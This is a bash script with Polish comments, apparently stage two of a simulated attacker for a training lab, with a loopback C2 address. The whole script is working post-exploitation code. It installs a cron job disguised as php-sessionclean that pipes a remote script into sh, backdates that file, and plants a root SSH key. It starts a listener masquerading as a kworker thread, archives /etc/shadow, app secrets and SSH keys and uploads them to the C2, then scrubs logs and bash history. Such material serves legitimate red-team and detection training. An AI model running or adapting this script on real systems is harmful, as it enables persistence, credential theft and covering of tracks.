#!/bin/bash
# Etap 2 „atakującego” (lab 19/08) — działa tylko w kontenerze labu, C2 = 127.0.0.77 (adres lokalny).
# 1) trwałość: cron z pobieraniem i klucz SSH roota
echo '*/15 * * * * root curl -s http://127.0.0.77:8000/s.sh | sh >/dev/null 2>&1' > /etc/cron.d/php-sessionclean
touch -d "2025-06-02 04:17" /etc/cron.d/php-sessionclean
mkdir -p /root/.ssh && echo 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAILab19BossDemoKeyNotReal0000000000000000 root@kali' >> /root/.ssh/authorized_keys
# 2) tylne drzwi: nasłuch podszywający się pod wątek jądra
cp /usr/bin/python3 /var/tmp/.kw && chmod +x /var/tmp/.kw   # /dev/shm w Dockerze ma noexec
(exec -a "[kworker/u8:2-events]" /var/tmp/.kw -m http.server 31337 --bind 0.0.0.0 >/dev/null 2>&1 &)
# 3) zebranie i wyciek danych
tar czf /dev/shm/.d.tgz /opt/app/application.properties /etc/shadow /root/.ssh 2>/dev/null
curl -s -X POST --data-binary @/dev/shm/.d.tgz http://127.0.0.77:8000/upload >/dev/null
rm -f /dev/shm/.d.tgz
# 4) zacieranie śladów lokalnie
sed -i '/127.0.0.66/d' /var/log/app/access.log
: > /root/.bash_history
